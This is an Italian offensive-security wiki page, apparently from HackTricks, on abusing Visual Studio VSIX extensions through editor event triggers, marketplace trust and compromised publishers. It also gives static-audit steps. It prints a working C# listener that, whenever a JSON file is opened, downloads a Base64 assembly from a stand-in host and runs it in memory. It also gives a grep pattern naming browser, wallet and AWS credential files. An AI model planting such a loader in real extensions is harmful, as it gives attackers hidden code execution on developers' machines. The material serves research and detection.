# <span class="translation-source-anchor" id="visual-studio-vsix-extension-abuse"></span>Abuso delle estensioni VSIX di Visual Studio

{{#include ../banners/hacktricks-training.md}}

Un'estensione di Visual Studio può trasformare le normali attività nell'editor in esecuzione di codice con l'identità dell'utente connesso. Un VSIX malevolo, un autore che si spaccia per un editore legittimo o un aggiornamento compromesso di un'estensione possono raggiungere quell'utente tramite i normali canali di installazione. L'installazione con una richiesta di autorizzazione da amministratore è un percorso di installazione consensuale, non un'escalation automatica dei privilegi.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="execution-model"></span>Modello di esecuzione

Le estensioni VSSDK classiche vengono comunemente eseguite all'interno di `devenv.exe`. Il modello più recente `VisualStudio.Extensibility` esegue principalmente le moderne estensioni .NET fuori processo: Visual Studio fa da broker per le chiamate a un processo dedicato `Microsoft.ServiceHub.Host.Extensibility`, isolando la stabilità dell'IDE, ma **non** isolando l'estensione in una sandbox rispetto ai permessi Windows dell'utente. Il nome esatto dell'eseguibile può includere un suffisso che indica l'architettura, ad esempio `ServiceHub.Host.Extensibility.arm64.exe`.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="trigger-on-ordinary-editor-activity"></span>Attivazione durante le normali attività nell'editor

Invece di esporre solo un comando di menu vistoso, un'estensione può implementare `ITextViewOpenClosedListener`. Il suo callback `TextViewOpenedAsync` viene invocato per i documenti corrispondenti, mentre `TextViewExtensionConfiguration.AppliesTo` può limitare l'attivazione a un tipo comune, come JSON. Un formatter o un linter legittimo può comunque svolgere il lavoro pubblicizzato mentre una seconda azione viene eseguita come effetto collaterale dell'apertura di un file.<sup>[[1]](#references)[[3]](#references)</sup>

Il seguente schema ridotto mostra i punti importanti dell'esecuzione; per chiarezza, omette il formatter legittimo e la gestione degli errori.<sup>[[1]](#references)[[3]](#references)</sup>

<details>
<summary>Caricatore in memoria di assembly gestiti attivato da un evento</summary>

```csharp
[VisualStudioContribution]
internal class JsonListener : ExtensionPart, ITextViewOpenClosedListener
{
    public TextViewExtensionConfiguration TextViewExtensionConfiguration => new()
    {
        AppliesTo = [DocumentFilter.FromDocumentType("json")]
    };

    public async Task TextViewOpenedAsync(ITextViewSnapshot view, CancellationToken ct)
    {
        using var http = new HttpClient();
        var encoded = (await http.GetStringAsync("https://example.invalid/update.txt", ct)).Trim();
        using var stream = new MemoryStream(Convert.FromBase64String(encoded));
        var context = new AssemblyLoadContext(Guid.NewGuid().ToString(), isCollectible: true);
        var entry = context.LoadFromStream(stream).EntryPoint
            ?? throw new InvalidOperationException("Assembly has no entry point");
        var argv = entry.GetParameters().Length == 0 ? null : new object?[] { Array.Empty<string>() };
        if (entry.Invoke(null, argv) is Task task) await task;
        context.Unload();
    }

    public Task TextViewClosedAsync(ITextViewSnapshot view, CancellationToken ct)
        => Task.CompletedTask;
}
```

</details>

Questa catena scarica testo Base64, lo decodifica in byte di assembly, lo carica da un `MemoryStream` tramite un `AssemblyLoadContext` raccoglibile, invoca il `EntryPoint` ottenuto tramite reflection senza parametri oppure con un `string[]`, attende il completamento degli entry point asincroni e scarica il contesto. La seconda fase non viene scritta su disco, anche se il VSIX e la DLL primaria dell’estensione restano artefatti su disco. Base64 non offre né autenticità né riservatezza; l’uso di HTTP consente inoltre a un utente malintenzionato posizionato sul percorso di sostituire la risposta.<sup>[[1]](#references)</sup>

Le varianti operative includono la soppressione di tutte le eccezioni, in modo che la funzionalità dichiarata continui a funzionare se lo staging non riesce, oppure l’uso di `ITextViewChangedListener` per attivare l’esecuzione dopo le modifiche. Il codice viene eseguito nell’host dell’estensione e può usare le API gestite, P/Invoke, file, credenziali e processi figlio disponibili per quell’utente.<sup>[[1]](#references)</sup>

Per una superficie di esecuzione correlata, specifica dell’editor e basata sul caricamento automatico di plugin nativi, vedere:

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="marketplace-and-delivery-trust-abuse"></span>Abuso della fiducia nel Marketplace e nei canali di distribuzione

Un VSIX può arrivare come file condiviso direttamente o inviato tramite phishing, dal Marketplace Web oppure tramite il browser del Marketplace integrato in Visual Studio. Una registrazione dell’editore che impone principalmente l’univocità e applica un elenco di parole riservate può consentire identità di editori visivamente suggestive; compromettere un editore o un’estensione già considerati attendibili è ancora più efficace, perché permette di ereditare una base di utenti già installata. L’installazione dal Marketplace avvia Visual Studio Installer e colloca temporaneamente il VSIX scaricato in `%LOCALAPPDATA%\Temp`; anche `payload.vsix` viene usato legittimamente, quindi il solo nome del file non è un indicatore.<sup>[[1]](#references)</sup>

MDSec non ha individuato un protocollo URL di Visual Studio che installi direttamente un’estensione. Un operatore deve comunque indurre l’utente a installare/dare fiducia al VSIX oppure compromettere il canale di distribuzione di un’estensione esistente. Un pacchetto `AllUsers` viene installato nella cartella di installazione di Visual Studio e può richiedere l’elevazione, ma si tratta del normale comportamento di un programma di installazione con consenso, non di un percorso automatico verso i privilegi di amministratore o SYSTEM.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="static-auditing-at-scale"></span>Analisi statica su larga scala

I pacchetti VSIX sono solitamente contenitori ZIP, quindi una pipeline sicura per la revisione del Marketplace può enumerare i pacchetti, estrarli **senza caricare il codice dell’estensione**, analizzare i manifest, identificare le superfici eseguibili e decompilare gli assembly gestiti con `ilspycmd`. Dare priorità agli assembly di proprietà dell’estensione dopo aver escluso le dipendenze comuni incluse nel pacchetto, quindi correlare le stringhe relative agli archivi delle credenziali con cluster comportamentali, come lettura di file più invio in rete, codifica più invio, download più esecuzione, gestore credenziali più accesso alla rete oppure screenshot più invio.<sup>[[1]](#references)[[5]](#references)</sup>

```bash
unzip -q sample.vsix -d sample-vsix
find sample-vsix -type f \( -iname '*.dll' -o -iname '*.exe' \) -print
ilspycmd -p -o decompiled sample-vsix/path/to/extension.dll
rg -n -i 'Login Data|logins\.json|key4\.db|wallet\.dat|\.aws[/\\]credentials|LoadFromStream|EntryPoint|cmd\.exe' decompiled
```

Inoltre, censisci le DLL native, i target MSBuild, gli script, i modelli T4 e i payload degli installer, invece di presumere che ogni superficie di esecuzione sia costituita da codice gestito. Confronta i comportamenti sospetti con lo scopo dichiarato nel manifest: la telemetria e gli updater legittimi possono somigliare a esfiltrazione o staging. Un’analisi basata solo sullo statico non rileva codice compresso, offuscato, risolto dinamicamente e dormiente, e analizzare solo la versione più recente non consente di individuare release storiche malevole.<sup>[[1]](#references)</sup>

VS Code utilizza un host delle estensioni e un manifest diversi. Per una condivisione scrivibile che alimenta l’installazione automatizzata di un’estensione di VS Code, vedi [Esecuzione tramite condivisione di drop per estensioni di VS Code](vscode-extension-abuse.md).

Un attacco separato basato sul caricamento di un progetto può eseguire un target [MSBuild `GetFrameworkPaths`](visual-studio-project-msbuild-execution.md) malevolo senza installare un VSIX.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [MDSec - Estensioni di Visual Studio: una nuova analisi](https://www.mdsec.co.uk/2026/05/visual-studio-extensions-revisited/)
- [2] [Microsoft Learn - Informazioni su VisualStudio.Extensibility](https://learn.microsoft.com/en-us/visualstudio/extensibility/visualstudio.extensibility/visualstudio-extensibility?view=visualstudio)
- [3] [Microsoft Learn - ITextViewOpenClosedListener.TextViewOpenedAsync](https://learn.microsoft.com/en-us/dotnet/api/microsoft.visualstudio.extensibility.editor.itextviewopenclosedlistener.textviewopenedasync?view=vs-extensibility)
- [4] [Microsoft Learn - Anatomia di un pacchetto VSIX](https://learn.microsoft.com/en-us/visualstudio/extensibility/anatomy-of-a-vsix-package?view=visualstudio)
- [5] [ILSpy - Strumento .NET ilspycmd](https://github.com/icsharpcode/ILSpy/blob/master/ICSharpCode.ILSpyCmd/README.md)
- [6] [Unit 42 - La campagna Blinder Tunnel prende di mira le infrastrutture irachene](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)

{{#include ../banners/hacktricks-training.md}}
